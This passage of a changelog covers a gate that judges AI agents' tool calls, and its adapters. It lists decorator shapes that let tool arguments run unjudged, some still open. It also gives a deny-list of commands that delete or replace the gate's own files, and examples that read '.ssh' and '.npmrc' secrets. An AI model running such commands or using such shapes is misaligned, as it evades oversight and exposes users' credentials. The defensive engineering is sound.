    judged: a decorator that takes the object under the very name the function has for
    that place and drops it (`def wrapper(table, *args, **kwargs)`), judged `{'limit':
    5}`, ran `table='archive'`. Stated, not changed. Under "Four decorator shapes", the
    fourth (a method that delegates to a free function and keeps its object) is refused
    by the kernel's walk, not by a rule of this gate's as the page said, and since 0.17.1
    also where that function's first parameter has no default (and the tool takes a
    parameter that is not keyword-only); and the second on a
    method, `functools.wraps(fn)` above `functools.lru_cache` above a wrapper that only
    passes its arguments on, is refused where that wrapper is itself a
    `functools.wraps(fn)` forwarder and a positional parameter of the method has a
    default (in 0.2.1 too: the gate counts that forwarder as a wrapper that names the
    method's parameters). The same forwarder without `functools.wraps`
    (`@functools.wraps(fn) @functools.lru_cache def wrapper(*args, **kwargs)`) is read
    and runs as judged. The page said such a stack is accepted "on a method as on a plain
    function"; it now lists the refused shape under "Refused although it runs
    correctly", with two remedies that each run as judged: the forwarder written without
    `functools.wraps` under the named cache, or `functools.lru_cache` applied to the
    method itself. Not changed. The places
    where an object names what it wraps now include a plain attribute of its class, which
    `_holds_wrapped` counts (an item of the review of 0.2.1 before its release). And a
    chain of `__wrapped__` whose link back is kept on a class, in a property or a slot, or
    answered by `__getattr__`, is not seen as one that comes back (the kernel's stated
    limit), which the page now says.
  - **Beside `recusal` 0.17.1, the verdicts of 0.2.1.** The review's generator of
    decorator stacks (not in the repository) and the probes of the reviews of 0.2.1 were
    run again with 0.2.1 beside 0.17.0 and beside 0.17.1. What moved: the method
    decorators above that take the object under another name and hand it on, which ran as
    judged and are refused; the ones that drop it, which Pydantic AI failed for want of
    the value and which are refused; and, refused either way, the reason, which for a
    bound object past a naming wrapper is now the kernel's (`BoundArgumentKept`) where it
    was this gate's. Beside 0.17.1, no stack of the generator or of the probes is read
    and run with a value no policy judged outside the limits the page states; beside
    0.17.0, none of the generator's either, and the held chain above, which the
    generator does not build, was.
- **`recusal-openai-agents` 0.2.4: the package requires `recusal` 0.17.1, whose walk
  refuses four shapes 0.2.3 gated and ran one place off, and the reasons that quote the
  kernel's text say what holds of its advice.** 0.2.4 changes no rule of the gate's own.
  Reproduced on `openai-agents` 0.24.0 and Python 3.12.5, each with a real tool of that
  shape run through this gate beside `recusal` 0.17.0 and beside 0.17.1.
  - **The floor is `recusal>=0.17.1`** (it was `>=0.17.0`). Beside 0.17.0 these were
    gated, and each ran with the judged values one place off; the walk of 0.17.1 refuses
    each before any policy is asked and before anything runs. Each is held by a test
    named `test_closed_` in `TestStatedLimits` that fails beside 0.17.0:
    - a held wrapper with a parameter of its own in the object's place, under a method
      decorator that keeps the object (`def second(mode, sql="x", force=False)`), which
      the package page stated as open: judged `sql="S"` and `force=True`, it ran
      `sql=True` and `force=False`;
    - a held `functools.wraps` wrapper that takes the object under another name and
      drops it (`def forward(receiver, *args, **kwargs): return run(*args, **kwargs)`
      over `def run(self, sql="x", force=False)`, called by a pass-through): it ran
      `self="S"`, `sql=True`, `force=False`;
    - a method decorator that takes the object as `self` over a class method, whose
      function has `cls`, and forgets to pass it on, which the page stated as open with
      the decorator that forgets the object: it ran `cls="S"`, `sql=True`,
      `force=False`;
    - found by running the review probes of 0.2.3 beside 0.17.1: a facade that drops
      its object, over a module function whose first parameter is named `cls`
      (`def execute(cls, sql="SELECT 1", note="")`), as a method of an instance. The
      gate's own rule takes `cls` for an object's place and does not refuse it: judged
      `sql="SELECT 1"` and `note="DELETE FROM audit_log"`, it ran `cls="SELECT 1"` and
      `sql="DELETE FROM audit_log"`.
  - **Refused although it runs correctly**, and gated by 0.2.3 beside 0.17.0: a method
    decorator that takes the object under another name than the method has for it and
    hands it on (`this` over `self`, `this` or `self` over a class method's `cls`); a
    held `functools.wraps` wrapper that does the same (`receiver` over `self`); and a
    held helper whose chain of `__wrapped__` comes back on itself. Each remedy the page
    gives (take the object under the method's name and hand it on by position; name the
    function the helper wraps, once) was run through this gate and runs as judged. Held
    by `test_refused_although_correct_beside_the_kernel_0_17_1`.
  - **The reasons.** A method facade over a function whose first parameter is not named
    `self` or `cls`, where the facade takes the object as `self` (and a
    `functools.partial` that binds an argument a wrapper takes as `first`), is now
    refused by the kernel's walk before the gate's own rule is asked, with the reason
    for a bound argument a wrapper may keep and the kernel's text, in place of the
    gate's own; the verdict is the same. The facade that takes the object in `*args` or under the function's own name, which
    the kernel's walk reads, keeps the gate's own reason. The note of 0.2.3, "The
    kernel's report below ends with advice of its own, which can be to call the refused
    function from a plain function and register that: do not follow that part.", is no
    longer true: the texts of 0.17.1 advise no plain function that calls the refused one,
    which a test of the adapter's lane now holds. It is gone from the reason for a
    callable that answers for another object, whose kernel advice (a `__wrapped__` of
    its own, every argument handed on, or what it calls registered) was run through
    this gate and removes the cause. The two reasons that quote the kernel's text for a
    bound argument (a held wrapper, and a bound argument a wrapper may keep) have a note
    of another kind in its place: "The kernel's report below ends with advice of its
    own. Where it is to take the argument under the name the function has for that
    place and hand it on by position, it removes the cause only where no other wrapper
    on the way keeps the object (a method decorator that does not pass `self` on): where
    one does, the tool so written can be gated and run every judged value one place off,
    so follow the advice above." Found while this release was prepared: for the held
    `def second(mode, ...)` above, the kernel's advice followed literally gives
    `def second(self, sql="x", force=False): return run(self, sql, force)` under the
    same decorator, which the walk reads, and which ran `self="S"`, `sql=True`,
    `force=False`; and for a decorator that takes the object as `this` under one that
    drops it from `*args`, renaming it `self` gives the same. The gate's advice (give
    the held wrapper no parameter of its own; write the method out, its parameters
    passed on by keyword) is gated and runs as judged in both. `TestReasonAdvice`
    follows both pieces of advice on a real tool of each kind. The kernel's advice is
    the kernel's; this entry changes nothing under `recusal/`.
  - **Stated as open on the package page**, beside 0.17.1, which states each under
    "Still read, by design": a method decorator that forgets the object where it takes
    it under the name the method has for it (`self`, or `cls` for a class method), in
    `*args`, or names the method's parameters and passes them on without it, and one that
    keeps the object and calls a held wrapper whose leading place has the method's name;
    and a held wrapper that names nothing as `__wrapped__`, takes the object under
    another name and drops it. Each is gated and runs every judged value one place off,
    and a test named `test_open_` holds each.
  - *Beside `recusal` 0.17.1*, on the tools of the adapter's tests and of the review
    probes of 0.2.3, the verdicts of 0.2.3 and 0.2.4 are the same; what 0.2.4 changes
    beside it is the floor and the words of the reasons. 0.2.3 installed beside 0.17.1
    gives these verdicts too, with the note above that is no longer true.
- **`recusal-google-adk` 0.2.2: the package requires `recusal` 0.17.1, every refusal the
  kernel's walk makes has a reason of its own that says how to remove the cause, and the
  package page states what that walk refuses, what it refuses that runs correctly, and
  what it still reads; and a method decorator that names the method's parameters and may
  drop the object, held or not, and a wrapper that takes a parameter under another kind
  than the function's, are refused by rules of the gate's own.** Reproduced on
  `google-adk` 2.14.0 and Python 3.12.5, each with a real tool of that shape run through
  a real agent with this gate beside `recusal` 0.17.1, and with 0.2.1 beside `recusal`
  0.15.1.
  - **The floor is `recusal>=0.17.1`** (0.2.1: `>=0.15.0`). Beside 0.15.1, 0.2.1 gated
    decorated tools that then ran a value no policy judged, each refused by the walk of
    0.16.0 or later before any policy is asked: a decorator that holds a second wrapper
    with a parameter of its own (`dry_run` ran at its default), and such a wrapper under a
    `functools.wraps(f)(functools.partial(helper, f))` decorator or under a
    `functools.lru_cache` named again for the function. Held by
    `test_closed_a_wrapper_with_a_parameter_of_its_own_that_0_2_1_ran`. The package
    imports the kernel's refusal classes, so beside an older kernel it fails at import
    rather than run; the stand-in for a kernel without them (`_NotInThisKernel`) and the
    question whether the walk takes `skip` (`_takes_skip`, for 0.15.0) are gone.
  - **How the ADK calls a tool.** By keyword: `FunctionTool.run_async` hands the prepared
    arguments to `_invoke_callable` in `google/adk/utils/_sync_runner.py`, which calls
    `target(**kwargs)`. So where the kernel's walk refuses a bound argument a wrapper may
    keep because a call by keyword would fail and one by position would run each value
    one place off (`BoundArgumentKept` and a `HiddenWrapper` new in 0.17.1), the ADK's call
    fails with a `TypeError` and nothing runs: beside 0.17.0, 0.2.1 gated both such shapes
    and the call raised. The package page says so.
  - **A reason of its own for each refusal.** 0.2.1 passed the kernel's text on, and the
    gate on main since then added, for two classes, advice to call the decorated function
    from a plain function and register that one (`HiddenWrapper`) or to call it from a
    plain function (`DispatchedAtCallTime`), which was not released: the gate reads a
    plain function's parameters and never its body, so the held wrapper's parameter or a
    registered implementation could run inside it unjudged. A declared signature was "it
    declares a signature that is not its own", and a stack the walk stops reading, a
    `functools.partial` tool and a tool whose annotations cannot be resolved were "its
    signature cannot be inspected". Now
    `HiddenWrapper`, `UnreadCache`, `DispatchedAtCallTime`, `OpenDispatch`,
    `PartialMethodSignature`, `BoundArgumentKept`, `DeclaredSignature` (naming
    `.declared`), `ProxiedCallable` and `WeakProxy`, the walk's `ValueError` for a
    class-based decorator that is a descriptor, a stack it stops reading, a partial and
    an unresolved annotation each have a reason that says what was found, why it is
    refused and what to write instead, ending "The gate reads a plain function's
    parameters and never its body, so a plain function that calls the refused one is
    gated with the cause still inside it." The gate's own reason is given only where the
    walk, made once more, raises word for word what the kernel reported; a reason about a
    parameter of the signature is the kernel's, as before. `TestKernelRefusals` holds
    each with a real tool of that shape, on the callback route and the plugin's, and
    holds the classes to every exception class `recusal.invocation` defines.
  - **The kernel's advice, where a reason quotes it.** The reasons for a `HiddenWrapper`
    and a `BoundArgumentKept` end with the kernel's text, which can advise taking the
    argument under the name the function has for it and handing it on by position. Found
    while this release was prepared: followed literally where another wrapper on the way
    keeps the object, it gives a tool that is gated and does not run as judged (under a
    method decorator that keeps the object, the held `def second(mode, sql="x",
    force=False)` renamed as the kernel advises raised `TypeError` from the ADK's call, and
    called by position ran `self="S"`, `sql=True`, `force=False`). Both reasons say so
    before the kernel's text: "Where it is to take the argument under the name the
    function has for that place and hand it on by position, it removes the cause only
    where no other wrapper on the way keeps the object (a method decorator that does not
    pass `self` on): where one does, the tool so written is gated and does not run as
    judged (called by keyword, as the ADK calls a tool, it raises a TypeError; called by
    position, it runs every judged value one place off), so follow the advice above."
    `TestReasonAdvice` follows every reason's advice on a real tool, and the kernel's in
    both cases: each is gated and runs as judged, but for the two the note names.
  - **Refused although it runs correctly**, newly beside 0.16.0 to 0.17.1, each gated by
    0.2.1 beside 0.15.1 and run through this gate: a matching `__text_signature__`, a
    class-based decorator with `__getattr__` over a plain function or over one that names
    a `__wrapped__`, a facade that passes a value of its own in its object's place, a
    `weakref.proxy` of a plain function under a decorator, a single-dispatch method
    nothing is registered on, a decorator that holds a weak proxy of a helper or a wrapper
    in another order, a method decorator or held wrapper that takes the object under
    another name and hands it on, a held helper whose `__wrapped__` comes back on itself,
    and a class method's cache named again under a partial helper. The package page lists
    each under the release that refuses it, with what to write instead, and
    `test_refused_although_correct_beside_the_kernels_of_0_16_0_to_0_17_1` holds each
    item of that list.
  - **A method decorator that names the method's parameters and may drop the object is
    refused**, by the rule `recusal-pydantic-ai` has for the object of a bound method
    past a wrapper that names a positional parameter (`_object_past_a_wrapper`), made for
    a call by keyword. The kernel's entry for 0.17.1 states the shape as read by design:
    `def wrapper(self, table, limit=10): return fn(table, limit)` under
    `functools.wraps(fn)`, over `def purge(self, table: str, limit: int = 10)`. Called by
    keyword, as the ADK calls it, the wrapper's named parameters take the judged values,
    and the body passes them on by position without the object: 0.2.1 beside 0.15.1 and
    this release as first prepared (48cd651) gated it, judged `{table: 't', limit: 5}`,
    and ran `self='t'`, `table=5`, `limit=10`; so did the same wrapper under
    `functools.wraps(fn)` written above a `functools.lru_cache` of it. Refused now where
    the values such a wrapper names after the object could move up a place and leave a
    parameter with a default to fill, or where the method's function takes its object
    otherwise than as a positional parameter with no default; where that parameter has
    no default, a wrapper that kept the object fails the call and the stack is read. The
    reason says what was found and to write the wrapper with `*args` and `**kwargs` after
    the object, handing them on with it, which is read and runs as judged. **Refused
    although it runs correctly:** the same wrapper that hands the object on (`return
    fn(self, table, limit)`). Held by
    `test_closed_a_decorator_that_names_the_parameters_and_drops_the_object` (it fails on
    48cd651) and the tests beside it. An ordinary method decorator (`def wrapper(self,
    *args, **kwargs)`) is read as before.
  - **What the review of the rule (at 0029945) found, closed.** The rule counted only the
    positional names a wrapper takes after the object, and a body can pass any name it
    takes on by position: `def w(self, *, account, amount=7, memo="m0"): return
    f(account, amount, memo)` over `def transfer(self, account: str, amount: int = 7,
    memo: str = "m0")` was gated, judged `{account: 'ACCT', amount: 55, memo: 'MEMO'}`, and
    ran `self='ACCT'`, `account=55`, `amount='MEMO'`, `memo='m0'`; so did the mixed forms,
    a class method, and each under an ordinary decorator, a cache, a `functools.partial`
    helper of the bound method or a free facade over it. Every name counts now. A held
    wrapper of the shape, called with the object by a decorator that names the function
    (`outer(self, *a, **k)` calling a held `inner(self, account, ...)`), ran the same:
    the gate now also walks the method's function with the object unbound, as
    `recusal-pydantic-ai` does, and refuses where that walk refuses a held wrapper for the
    object's place (`_HELD_OBJECT`). The reasons for a `functools.partial` tool and for a
    bound argument advised a plain function that hands the values on, and followed onto a
    decorated function the gate refuses alone, the decorator's `dry_run` ran unjudged:
    each now says that the function handed on to must be one the gate accepts as the tool
    itself, and how to check. The HiddenWrapper reason says the held wrapper must hand the
    object of a method on. The reason for a declared signature over annotations that
    `typing.get_type_hints` cannot resolve says both. **Refused although it runs
    correctly**, by these: the keyword-only wrapper that hands the object on (its
    signature is the dropping one's), and a held wrapper that takes the object as `self`
    and hands it on, by name or with `*args` and `**kwargs`; the kernel's advice for a
    held wrapper that takes the object under another name (take it under the function's
    name, by position) gives the second, and the note before the kernel's text says so.
    Each held by a test that fails on 0029945.
  - **What the confirmation review (at b0384a1) found, closed or stated.** The held drop
    under a plain `outer(*a, **k)`, which the walk with the object unbound reads too, was
    gated and ran one place off (released `recusal-pydantic-ai` 0.2.2 gates it as well):
    the gate now looks at what the callables on the way hold (closures, named globals, a
    decorator object's attributes), as the kernel's held rule does, and refuses a held
    `functools.wraps` wrapper that takes the object under the method's own name and names
    parameters after it (`_HELD_NAMING`), whatever the outer wrapper takes. And over
    `def transfer(self, account, amount, *, memo="m0")`, `def w(self, account, amount,
    memo="m0"): return f(account, amount, memo)` left the count nothing empty and ran
    `self='ACCT'`, `account=55`, `amount='MEMO'`: the rule `recusal-pydantic-ai` has for
    a wrapper that takes a parameter under another kind than the function's
    (`_kind_mismatch`) is this gate's now, asked first, with the widened count kept.
    **Refused although it runs correctly** by these: a held named wrapper that hands the
    object on under a plain outer, and a wrapper with another kind than the function's
    that hands its values on (`def w(sql="", *, limit=10): return fetch(sql, limit)`).
    **Stated as open:** a method wrapper with the method's own kinds that drops the
    object where no value can move into a place with a default is read; a body that
    hands every value on fails with `TypeError` and nothing runs, and one that leaves a
    keyword out runs the function's default for it (`def w(self, account, *, amount=7,
    memo="m0"): return f(account, amount)` over `def transfer(self, account: str, *,
    amount: int = 7, memo: str = "m0")` ran `self='ACCT'`, `account=55`, `amount=7`), the
    decorator's own code. Each held by a test that fails on b0384a1. The final pass (at
    1820659) found two false refusals of that look: the function a wrapper decorates sits
    in its closure, and a cache keeps it in its own dictionary, so an ordinary decorator
    stacked over a wrapper that restates the method's parameters was refused as holding a
    second wrapper. A held value now counts only where it is not what the walk itself
    stands on or steps through; held by tests that fail on 1820659. The check of that
    fix (at 0352078) found that a second condition, that the held value wrap a callable
    the walk reads, let two held drops through that 1820659 refused (a held wrapper of a
    `functools.partial(f)`, and one of another object's bound method; each ran one place
    off): it is gone, and the look fails closed. So a decorator whose body merely names
    an unrelated module-level `functools.wraps` function that takes the object's name is
    refused although it runs correctly, and the page lists it with what to write instead.
    The look also follows what a held wrapper holds and names in turn, which closes a
    held drop two deep (`outer` holding `middle = wraps(inner)(lambda *a, **k: inner(*a,
    **k))`, which holds the named drop `inner`). Held by tests that fail on 0352078.
    The check of that (at a603b4e) found that the look stopped at its bound of 512 held
    values and then accepted the tool, so a held drop it had not reached ran one place
    off; past the bound the tool is now refused, and the page lists that too.
  - **Stated as open on the package page**, each held by a test named `test_open_`: a
    method decorator that forgets to pass the object on (gated; the ADK's call raises
    `TypeError`, and nothing runs), the same where the place it leaves has a default
    (that parameter runs at its default, which no policy judged), a wrapper over a plain
    function that restates its parameters and hands the values on in other places in its
    body (the decorator's own code: it runs what the body passes), a held wrapper without
    `functools.wraps` that takes the object under another name and drops it (gated; the
    call raises), and a held wrapper the kernel's walk does not find (one that names
    nothing as `__wrapped__`, and one a `functools.partial` binds as an argument: its
    parameter runs at its default). The kernel's entries for 0.17.0 and 0.17.1 state each
    as read. The page no longer says that a kernel later than 0.15.1 is not released.
  - **Released here, from main since 0.2.1:** the reasons for a held wrapper and a
    dispatcher that the 0.16.0 entry below lists as not released (rewritten here, as
    above), and the walk that decides which `None` defaults to write is given the names
    the ADK injects (`tool_context`, `input_stream`), so that it does not refuse what the
    signature check accepted and write every `None` default for no reason.
- **`recusal-openai` 0.2.3: the package requires `recusal` 0.17.1, every refusal the
  kernel's walk makes has a reason of its own that says how to remove the cause, a method
  decorator that names the method's parameters and passes them on without the object is
  refused where a body that kept the object could run, and the package page states what
  is refused although it runs correctly and what is open.** Reproduced on `openai==3.49.0` and Python 3.12.5, each with a real tool
  of that shape run through the Responses loop (`gate_function_calls`), with this gate
  beside `recusal` 0.17.1 and with 0.2.2 beside `recusal` 0.15.1.
  - **The floor is `recusal>=0.17.1`** (0.2.2: `>=0.15.0`). Beside 0.15.1, 0.2.2 gated
    decorated tools that then ran a value no policy judged, each refused by the walk of
    0.16.0 or later before any policy is asked: a decorator that holds a second wrapper
    with a parameter of its own (`skip_review` and `timeout` ran at their defaults), also
    with a `weakref.proxy` or a single-dispatch function on the way; a held helper with a
    parameter of its own whose `__wrapped__` names itself; and a held `functools.wraps`
    wrapper that takes the object under another name and drops it, over a function whose
    first parameter has a default (it ran at that default). Held by
    `test_a_decorator_applied_inside_anothers_closure_is_refused` and the tests of
    `TestKernel0171` in `tests/test_openai_responses_gate.py`. The package asks the
    kernel's version at import and imports the kernel's refusal classes, so beside a
    kernel older than 0.17.1 it raises `ImportError` naming the floor
    (`test_the_package_does_not_import_beside_a_kernel_without_the_walk`); the stand-in
    for a kernel without those classes (`_NotInThisKernel`, `_walk_refusal`) is gone.
  - **How this gate calls a tool.** By keyword: `_judge` binds the decoded arguments to
    the tool's signature by name and calls `func(**invocation)`, and only what a callable
    on the way binds goes in by position (the object of a bound method, the positional
    arguments of a `functools.partial`). So where the kernel's walk refuses a bound
    argument a wrapper may keep because a call by keyword would fail and one by position
    would run each value one place off (`BoundArgumentKept`, and the `HiddenWrapper` new in
    0.17.1), the call this gate makes fails with a `TypeError` and nothing runs: beside
    0.15.1, 0.2.2 gated such shapes (a facade that drops its object over a function whose
    first parameter has no default, a held wrapper that does the same) and the call raised
    out of the gate. The package page says so, and `test_the_gate_calls_a_tool_by_keyword`
    holds it.
  - **A reason of its own for each refusal.** 0.2.2 passed the kernel's text on in
    parentheses, so a declared signature was "it declares a signature that is not its
    own", and a stack the walk stops reading, a `functools.partial` tool and a callable
    object whose class does not annotate its parameters were "its signature cannot be
    inspected". The gate on main since then
    (not released) added, for two classes, advice to call the decorated function from a
    plain function and register that one (`HiddenWrapper`) or to call it from a plain
    function (`DispatchedAtCallTime`): the gate reads a plain function's parameters and
    never its body, so the held wrapper's parameter or a registered implementation would
    run inside it unjudged. Now `HiddenWrapper`, `UnreadCache`, `DispatchedAtCallTime`,
    `OpenDispatch`, `PartialMethodSignature`, `BoundArgumentKept`, `DeclaredSignature`
    (naming `.declared`), `ProxiedCallable` and `WeakProxy`, the walk's `ValueError` for a
    class-based decorator that is a descriptor, a stack it stops reading, a partial and a
    tool that cannot be inspected each have a reason that says what was found, why it is
    refused and what to write instead, ending "The gate reads a plain function's
    parameters and never its body, so a plain function that calls the refused one is
    gated with the cause still inside it." The gate's own reason is given only where the
    walk, made once more, raises word for word what the kernel reported; a reason about a
    parameter of the signature is the kernel's, as before. `TestKernel0171` holds each with
    a real tool of that shape, and holds the classes to every exception class
    `recusal.invocation` defines.
  - **Every reason's advice, followed literally, runs as judged or is refused.** The
    review at `a2cfa95` found one exception: the second advice for a bound argument
    (write the method out and pass the values on to the function by keyword), followed
    over a function with a wrapper of its own (`dry_run`), was gated and ran
    `dry_run=False` unjudged. It now says to pass them on to a function this gate accepts
    when it is registered on its own, to check that by registering it alone first, and
    otherwise to call the undecorated function, never a decorated one
    (`test_the_advice_for_a_bound_argument_where_the_function_is_decorated`).
    `test_the_advice_of_every_reason_followed_literally_runs_as_judged`,
    `test_the_advice_for_a_bound_argument_followed_literally` and
    `test_the_advice_for_the_gates_own_rule_followed_literally` write the tool each
    reason says to write and run it through the gate: each is gated and runs as judged,
    and where a second cause stood behind the first (a wrapper with a parameter of its own
    behind a proxy), the rewritten tool is refused for that one.
  - **The kernel's advice, where a reason quotes it.** The reasons for a `HiddenWrapper`
    and a `BoundArgumentKept` end with the kernel's text, which can advise taking the
    argument under the name the function has for that place and handing it on by
    position. Found while this release was prepared: followed literally where a method
    decorator on the way drops the object, it does not remove the cause. The held `def
    second(mode, sql="x", force=False)` renamed `self` is refused by this gate (its rule
    for a bound object walks the method's function, and the kernel's walk refuses the
    held wrapper there); the inner decorator's `this` renamed `self`, under one that drops
    the object from `*args`, is gated, and the call raises `TypeError` out of the gate (by
    position it ran `sql=True`, `force=False` for judged `sql="S"`, `force=True`). Both
    reasons say so before the kernel's text: "Where it is to take the argument under the
    name the function has for that place and hand it on by position, it removes the cause
    only where no other wrapper on the way keeps the object (a method decorator that does
    not pass `self` on): where one does, the tool so written can be gated and does not run
    as judged (called by keyword, as this gate calls a tool, it raises a TypeError; called
    by position, it runs every judged value one place off), so follow the advice above."
    Held by `test_the_kernels_rename_advice_where_another_wrapper_keeps_the_object`, which
    also runs the gate's advice in both cases: gated, and as judged.
  - **A method decorator that names the method's parameters and passes them on without
    the object is refused** where a body that kept the object could run without failing
    (0.2.2 gated it, beside every kernel). `def wrapper(self, table,
    limit=10): return fn(table, limit)` under `functools.wraps(fn)` over `def purge(self,
    table: str, limit: int = 10)`: judged `{'table': 't', 'limit': 5}`, it ran
    `self='t'`, `table=5`, `limit=10`, also under a `functools.lru_cache` named again. The
    kernel's entry for 0.17.1 states it under "Still read, by design", and
    `recusal-pydantic-ai` refuses it by a rule of its own; this gate now has the same rule
    (`_kept_object_reason`, after `recusal-pydantic-ai`'s `_bound_past_a_wrapper`): a
    bound object handed in by position past a wrapper that names a positional parameter,
    where a wrapper that kept the object would not make the call by keyword fail. Asked
    of every callable the kernel's walk reads, and only of a tool that walk reads to the
    end; what it cannot read refuses the tool. Held by
    `test_closed_a_method_decorator_that_passes_the_parameters_on_without_the_object`,
    and its limits by `test_the_gates_own_rule_reads_what_keeping_the_object_would_fail`.
    The review of this change (at `a2cfa95`) found the rule read a wrapper that takes the
    method's parameters as keyword-only, or some of them, and passes them on by position
    (`def wrapper(self, *, account, amount=7, memo="m0"): return fn(account, amount,
    memo)`): gated, judged `account='ACCT'`, `amount=55`, `memo='MEMO'`, it ran
    `self='ACCT'`, `account=55`, `amount='MEMO'`, also over a required `amount`, on a
    class method, under a cache, a cache named again and a facade of the bound method.
    The rule now also refuses a wrapper that takes a parameter as another kind than the
    method (as `recusal-pydantic-ai`'s rule of kinds does), counts a wrapper's keyword-only
    parameters among the values that can move a place, and, where they fill every
    positional place, refuses a keyword-only parameter of the method with a default.
    A keyword-only wrapper over a method whose keyword-only parameters have no default is
    read: it runs as judged where it hands the object on and raises `TypeError` where it
    drops it. Held by `test_closed_a_method_wrapper_that_takes_a_parameter_as_another_kind`,
    `test_closed_the_same_under_a_cache_a_class_method_and_a_facade` and
    `test_the_kind_rule_reads_a_wrapper_whose_kinds_match_the_methods`, each of which
    fails at `a2cfa95`. The same review found that where the rule's reading of the
    method's function on its own is refused by the kernel's walk (a decorator that holds
    a second method wrapper taking `self`), the reason passed on the kernel's words as if
    the kernel refused the tool, which it reads; the reason now says the refusal is this
    gate's (`test_refused_although_correct_a_held_method_relay_with_a_reason_that_is_true`).
    Stated as open, not changed: such a held wrapper that drops the object, under a
    pass-through `outer(*args, **kwargs)`, is gated and runs one place off; the rule reads
    the walk's levels, not what a wrapper holds
    (`test_open_a_held_method_wrapper_that_drops_the_object_under_a_pass_through`).
  - **Refused although it runs correctly**, newly beside 0.16.0 to 0.17.1, each gated by
    0.2.2 beside 0.15.1 and run through this gate (the release that first refuses each
    was found by running 0.2.2 beside 0.16.0, 0.17.0 and 0.17.1): a class-based decorator
    with `__getattr__` over a plain function or over one that names a `__wrapped__`, a
    single-dispatch function called with its first argument by position (a method's
    object, or through a wrapper that restates the parameters) with implementations only
    for other types or with none, a matching `__text_signature__` under a
    `functools.wraps(f)(functools.partial(helper, f))` decorator, a facade that hands its
    object on to a function with another name for that place or passes a value of its own
    there, a `weakref.proxy` of a plain function under a decorator or held by one, an
    object that shows another class and whose `__call__` names the parameters, a decorator
    that holds a wrapper in another order, a method decorator or held wrapper that takes
    the object under another name and hands it on, a held helper whose `__wrapped__`
    comes back on itself, and a class-based decorator that binds as a method under a
    partial helper decorator applied to it; and, by this gate's own rule, a method
    decorator that restates the method's parameters and hands the object on, one that
    takes them as another kind and hands it on, one that takes the object as `self` and
    hands it on above two class-based or partial helper decorators (the rule counts each
    value such a callable binds as one that could move into the object's place, as
    `recusal-pydantic-ai`'s does), and a decorator that holds a second method wrapper and
    hands the object on to it. The package page lists each under
    the release that refuses it, with what to write instead, and
    `test_refused_although_correct_beside_the_kernels_of_0_16_0_to_0_17_1` holds each item
    of that list and its remedy.
  - **Stated as open on the package page**, each held by a test named `test_open_`: a
    method decorator that forgets to pass the object on (gated; this gate's call raises
    `TypeError`, and nothing runs), the same where the place it leaves has a default
    (that parameter runs at its default, which no policy judged), a held wrapper without
    `functools.wraps` that takes the object under another name and drops it (gated; the
    call raises), a held wrapper the kernel's walk does not find (its parameter runs
    at its default), and a held method wrapper that names the method's parameters and
    drops the object, under a pass-through (it runs one place off). The kernel's entries
    for 0.17.0 and 0.17.1 state each but the last as read.
  - **The page.** The three points that stated what is not seen beside `recusal` 0.15.0
    or 0.15.1, with their sentences that a later kernel is not released and their advice
    to call the function from a plain function, are replaced by what the walk of 0.17.1
    refuses, how this gate calls a tool, and the gate's rule above. "What a wrapper does
    in its own body" now also names a wrapper that passes the values on in other places,
    and the remedy for a `functools.partial` or a callable object is a plain function that
    does the work in its own body, where it said one that "closes over what it needs".
  - **The review tooling.** Three mutations of `tools/review/openai/mutate.py` named text
    the source no longer has (the floor, the import check, a reason the gate passes on);
    each now names the new text. The number of mutations is the same.

## [0.23.3] - 2027-01-09

For 0.23.3 of the kernel, a PATCH release. The deny-list guards the gate's own files against
more commands, reads a long or deep line further or refuses it, and refuses `git clean` with
or without `-f`. A new gate starts without Python's site module, so a start-up file of the
project cannot run before it. **Existing projects:** a gate that is there keeps working, with
the start it has. `recusal init --repair-launcher` gives it the new one and keeps your policy;
"Existing projects" below says how. The plugin's vendored copy is regenerated. Each adapter
stays on its own version.

### Added

- **A gate that starts without Python's site module.** Python reads path files and start-up
  files of its environment before it runs a program, and where a project was installed in
  editable mode, a file of the project could run there before the gate. The gates that
  `recusal init` writes, for Claude Code and for Codex, and the plugin's now start with `-I
  -S`: no `PYTHON*` variable, no path file and no start-up file is read. The gate file finds
  recusal itself, in the package folders of the Python that runs it, in a part that `init`
  writes above your policy. It refuses every call, and says why, where recusal is missing
  there, damaged or older than the gate file. A Claude Code gate refuses an editable install
  too, or one that only a path file leads to. A Codex gate then loads recusal from the folder
  `init` wrote into the gate file. Codex's command also refuses where the Python it names is
  gone.
- **`recusal init --repair-launcher` repairs a Codex gate too** (with `--host codex`, and with
  `--scope user` for the gate of every project), and writes the start into the gate file.
- **`recusal doctor` says how the gate starts and which recusal it runs with**: the lines
  `gate_start`, `gate_python` and `gate_recusal`. It says that settings files are in force only
  where it knows that the gate reads them. [`docs/CLI.md`](docs/CLI.md#doctor) lists them.

### Changed

- **Refused now, let through by 0.23.2.** Some of these passed on the `Bash` tool alone, and
  were refused already on the `PowerShell` tool or for an MCP tool.
  - **Removing the gate's files with `trash`, `gio trash`, `srm` or `rimraf`.** Each is read as
    `rm` is: `trash .claude`, `npx rimraf .git`.
  - **Unpacking, fetching, splitting or patching into a folder the gate rests on**, with `tar`,
    `unzip`, `wget`, `scp`, `ditto`, `split`, `patch`, `python -m zipfile -e` or the `w` of
    `sed`: `tar xzf a.tgz -C .claude/hooks`, `unzip a.zip -d .git/hooks`. Such a line names the
    folder and not the files that come out of the archive.
  - **`git clean` without `-f`, and with `-i`.** git asks for `-f` only while its setting
    `clean.requireForce` is on, and the answers `-i` asks for can be written on the line.
    Switching that setting off is refused too. A dry run (`git clean -n`, `git clean -nd`) and
    a call for its help pass.
  - **Clearing or moving the environment the gate runs from.** Where the gate runs from a
    virtual environment, a command that moves its folder, copies another over it, links
    another in its place or clears it is refused: `mv .venv old`, `python -m venv --clear
    .venv`, `uv venv --clear`. Installing into it and running from it pass.
  - **A folder the gate rests on, named late in a line or in more than one brace group.** `mv`,
    `cp`, `rm`, `Move-Item` and `Remove-Item` are refused for such a folder also where more
    than 256 characters stand before it, and `mv .cl{a,b}{u,v}de x` is refused as `mv .claude
    x` is.
  - **The gate's own package, removed at the end of a long list** or after more than seven
    options: `pip uninstall` with 70 packages and `recusal` as the last.
  - **A PowerShell command whose output a variable is given** is judged as the same command
    alone. From a project that stands in your home folder, `$a = Get-Content ../.npmrc` and
    `$a = Copy-Item ../.ssh D:\out -Recurse` are refused. So is one in a block that a variable
    is given. And a line with a block comment is judged without the comment as well.
- **A long or deep line is read further, or refused as not read whole.** 0.23.2 stopped at some
  lengths and said nothing. Now every value of a line's variable, every item of an array, a
  value or a brace group of any length and any number of options are read, and a command in
  quotes inside quotes is read to the eighth shell. The line is refused past that shell, past
